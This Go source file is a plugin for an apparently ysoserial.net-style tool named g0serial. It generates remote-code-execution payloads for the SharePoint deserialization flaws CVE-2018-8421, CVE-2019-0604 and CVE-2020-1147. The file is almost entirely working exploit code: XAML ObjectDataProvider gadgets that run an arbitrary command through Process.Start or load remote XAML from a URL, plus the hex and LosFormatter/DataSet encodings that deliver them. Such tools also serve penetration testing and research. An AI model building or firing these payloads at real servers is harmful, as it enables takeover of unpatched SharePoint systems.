package plugin

import (
	"flag"
	"fmt"
	"io"
	"strings"

	"g0serial/internal/escape"
	"g0serial/internal/formatter"
	"g0serial/internal/gadget"
	"g0serial/internal/spec"
)

func init() { Register(&SharePoint{}) }

// sharepoint
type SharePoint struct{}

func (*SharePoint) Name() string { return "SharePoint" }

func (*SharePoint) Description() string {
	return "Generates payloads for CVE-2020-1147, CVE-2019-0604 and CVE-2018-8421"
}

func (*SharePoint) Help() string {
	return `Plugin: SharePoint - Generates payloads for SharePoint deserialization CVEs

Options:
      --cve=CVE        CVE-2020-1147 | CVE-2019-0604 | CVE-2018-8421
      --useurl         use the XAML URL instead of a direct command
  -g, --gadget=NAME    gadget for CVE-2020-1147 (default: TypeConfuseDelegate)
  -c, --command=CMD    command to execute, or the XAML URL with --useurl

Example:
  g0serial -p SharePoint --cve CVE-2019-0604 -c "cmd /c calc"
`
}

func (p *SharePoint) Build(args []string, opts spec.Options) ([]byte, error) {
	var cve, gadgetName, command string
	var useurl bool
	fs := flag.NewFlagSet("SharePoint", flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	fs.StringVar(&cve, "cve", "", "CVE")
	fs.BoolVar(&useurl, "useurl", false, "use XAML URL")
	fs.StringVar(&gadgetName, "g", "TypeConfuseDelegate", "gadget")
	fs.StringVar(&gadgetName, "gadget", "TypeConfuseDelegate", "gadget")
	fs.StringVar(&command, "c", "", "command")
	fs.StringVar(&command, "command", "", "command")
	if err := fs.Parse(args); err != nil {
		return nil, err
	}
	if cve == "" || command == "" {
		return nil, fmt.Errorf("--cve and --command are required")
	}
	if gadgetName == "" {
		gadgetName = "TypeConfuseDelegate"
	}

	var payload string
	switch strings.ToLower(cve) {
	case "cve-2018-8421":
		payload = cve20188421(command, useurl)
		payload += "\r\n\r\n<!--\r\nDetails: https://www.nccgroup.com/research/technical-advisory-bypassing-microsoft-xoml-workflows-protection-mechanisms-using-deserialisation-of-untrusted-data/\r\n-->"
	case "cve-2019-0604":
		payload = cve20190604(command, useurl)
		payload += "\r\n\r\n<!--\r\nDetails: https://www.thezdi.com/blog/2019/3/13/cve-2019-0604-details-of-a-microsoft-sharepoint-rce-vulnerability\r\n-->"
	case "cve-2020-1147":
		var err error
		payload, err = cve20201147(gadgetName, command, opts)
		if err != nil {
			return nil, err
		}
		payload += "\r\n\r\n<!--\r\nDetails: https://srcincite.io/blog/2020/07/20/sharepoint-and-pwn-remote-code-execution-against-sharepoint-server-abusing-dataset.html\r\n-->"
	default:
		return nil, fmt.Errorf("unsupported CVE %q", cve)
	}
	return []byte(payload), nil
}

func cve20188421(command string, useurl bool) string {
	if useurl {
		return `<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><ValidateWorkflowMarkupAndCreateSupportObjects xmlns="http://microsoft.com/sharepoint/webpartpages"><workflowMarkupText><![CDATA[
<SequentialWorkflowActivity x:Class="." x:Name="Workflow2" xmlns:x="http://schemas.microsoft.com/winfx/2006/xaml"
xmlns="http://schemas.microsoft.com/winfx/2006/xaml/workflow">
<Rd:ResourceDictionary xmlns:Rd="clr-namespace:System.Windows;Assembly=PresentationFramework,
Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" Source="` + escape.XMLAttribute(command) + `"/>
</SequentialWorkflowActivity>
]]></workflowMarkupText>
<rulesText></rulesText><configBlob></configBlob><flag>2</flag></ValidateWorkflowMarkupAndCreateSupportObjects></soap:Body></soap:Envelope>`
	}

	cmd := spec.SplitCommand(command, false)
	cmdPart := `<Diag:ProcessStartInfo FileName="` + escape.XMLAttribute(cmd.FileName) + `"`
	if cmd.HasArgs {
		cmdPart += ` Arguments="` + escape.XMLAttribute(cmd.Arguments) + `"`
	}
	cmdPart += `>`

	return `<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><ValidateWorkflowMarkupAndCreateSupportObjects xmlns="http://microsoft.com/sharepoint/webpartpages"><workflowMarkupText><![CDATA[
<SequentialWorkflowActivity x:Class="." x:Name="Workflow2" xmlns:x="http://schemas.microsoft.com/winfx/2006/xaml"
xmlns="http://schemas.microsoft.com/winfx/2006/xaml/workflow">
<Rd:ResourceDictionary xmlns:System="clr-namespace:System;assembly=mscorlib, Version=4.0.0.0,
Culture=neutral, PublicKeyToken=b77a5c561934e089" xmlns:Diag="clr-namespace:System.Diagnostics;assembly=System,
Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089" xmlns:Rd="clr-namespace:System.Windows;Assembly=PresentationFramework,
Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" xmlns:ODP="clr-namespace:System.Windows.Data;Assembly=PresentationFramework, Version=4.0.0.0, Culture=neutral,
PublicKeyToken=31bf3856ad364e35">
<ODP:ObjectDataProvider x:Key="LaunchCmd" MethodName="Start">
<ObjectDataProvider.ObjectInstance><Diag:Process><Diag:Process.StartInfo>` + cmdPart + `</Diag:ProcessStartInfo></Diag:Process.StartInfo></Diag:Process>
</ObjectDataProvider.ObjectInstance>
</ODP:ObjectDataProvider>
</Rd:ResourceDictionary>
</SequentialWorkflowActivity>
]]></workflowMarkupText>
<rulesText></rulesText><configBlob></configBlob><flag>2</flag></ValidateWorkflowMarkupAndCreateSupportObjects></soap:Body></soap:Envelope>`
}

const cve20190604Type = "System.Data.Services.Internal.ExpandedWrapper`2[[System.Windows.Markup.XamlReader,PresentationFramework,Version=4.0.0.0,Culture=neutral,PublicKeyToken=31bf3856ad364e35],[System.Windows.Data.ObjectDataProvider,PresentationFramework,Version=4.0.0.0,Culture=neutral,PublicKeyToken=31bf3856ad364e35]],System.Data.Services,Version=4.0.0.0,Culture=neutral,PublicKeyToken=b77a5c561934e089:"

func cve20190604(command string, useurl bool) string {
	var part1, part2 string
	if useurl {
		part1 = "Microsoft.VisualStudio.Text.Formatting.TextFormattingRunProperties,Microsoft.PowerShell.Editor,Version=3.0.0.0,Culture=neutral,PublicKeyToken=31bf3856ad364e35:"
		part2 = `<ResourceDictionary xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation" Source="` + escape.XMLAttribute(command) + `"/>`
	} else {
		part1 = cve20190604Type
		cmd := spec.SplitCommand(command, false)
		cmdPart := "<b:String>" + escape.XMLText(cmd.FileName) + "</b:String>"
		if cmd.HasArgs {
			cmdPart += "<b:String>" + escape.XMLText(cmd.Arguments) + "</b:String>"
		}
		part2 = `<ExpandedWrapperOfXamlReaderObjectDataProvider xmlns:a="http://www.w3.org/2001/XMLSchema-instance" xmlns:b="http://www.w3.org/2001/XMLSchema"><ExpandedElement/><ProjectedProperty0><MethodName>Parse</MethodName><MethodParameters><anyType a:type="b:string"><![CDATA[<ResourceDictionary xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation" xmlns:d="http://schemas.microsoft.com/winfx/2006/xaml" xmlns:b="clr-namespace:System;assembly=mscorlib" xmlns:c="clr-namespace:System.Diagnostics;assembly=system"><ObjectDataProvider d:Key="" ObjectType="{d:Type c:Process}" MethodName="Start"><ObjectDataProvider.MethodParameters>` + cmdPart + `</ObjectDataProvider.MethodParameters></ObjectDataProvider></ResourceDictionary>]]></anyType></MethodParameters><ObjectInstance a:type="XamlReader"/></ProjectedProperty0></ExpandedWrapperOfXamlReaderObjectDataProvider>`
	}
	payload := part1 + escape.MinifyXML(part2)
	var b strings.Builder
	b.WriteString("__bp")
	hexEncodeChar(rune(len(payload)<<2), &b)
	for _, r := range payload {
		hexEncodeChar(r, &b)
	}
	return b.String()
}

func hexEncodeChar(r rune, b *strings.Builder) {
	const hex = "0123456789abcdef"
	v := uint32(r)
	for i := 0; i < 4; i++ {
		b.WriteByte(hex[(v>>uint(i*4))&0xf])
	}
}

func cve20201147(gadgetName, command string, opts spec.Options) (string, error) {
	g, err := gadget.MustGet(gadgetName)
	if err != nil {
		return "", err
	}
	if !gadget.Supports(g, spec.FormatterLosFormatter) {
		return "", fmt.Errorf("gadget %s does not support LosFormatter", gadgetName)
	}
	node, err := g.Build(spec.FormatterLosFormatter, spec.SplitCommand(command, true), opts)
	if err != nil {
		return "", err
	}
	f, err := formatter.MustGet("LosFormatter")
	if err != nil {
		return "", err
	}
	los, err := f.Serialize(node, opts)
	if err != nil {
		return "", err
	}

	payload := `<DataSet>
  <xs:schema xmlns="" xmlns:xs="http://www.w3.org/2001/XMLSchema" xmlns:msdata="urn:schemas-microsoft-com:xml-msdata" id="somedataset">
    <xs:element name="somedataset" msdata:IsDataSet="true" msdata:UseCurrentLocale="true">
      <xs:complexType>
        <xs:choice minOccurs="0" maxOccurs="unbounded">
          <xs:element name="Exp_x0020_Table">
            <xs:complexType>
              <xs:sequence>
                <xs:element name="pwn" msdata:DataType="System.Data.Services.Internal.ExpandedWrapper` +
		"`2" + `[[System.Web.UI.LosFormatter, System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a],[System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35]], System.Data.Services, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089" type="xs:anyType" minOccurs="0"/>
              </xs:sequence>
            </xs:complexType>
          </xs:element>
        </xs:choice>
      </xs:complexType>
    </xs:element>
  </xs:schema>
  <diffgr:diffgram xmlns:msdata="urn:schemas-microsoft-com:xml-msdata" xmlns:diffgr="urn:schemas-microsoft-com:xml-diffgram-v1">
    <somedataset>
      <Exp_x0020_Table diffgr:id="Exp Table1" msdata:rowOrder="0" diffgr:hasChanges="inserted">
        <pwn xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">
        <ExpandedElement/>
        <ProjectedProperty0>
            <MethodName>Deserialize</MethodName>
            <MethodParameters>
                <anyType xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xsi:type="xsd:string">` + string(los) + `</anyType>
            </MethodParameters>
            <ObjectInstance xsi:type="LosFormatter"></ObjectInstance>
        </ProjectedProperty0>
        </pwn>
      </Exp_x0020_Table>
    </somedataset>
  </diffgr:diffgram>
</DataSet>`
	payload = strings.ReplaceAll(payload, "+", "%2B")
	payload = strings.ReplaceAll(payload, "&", "%26")
	return payload, nil
}
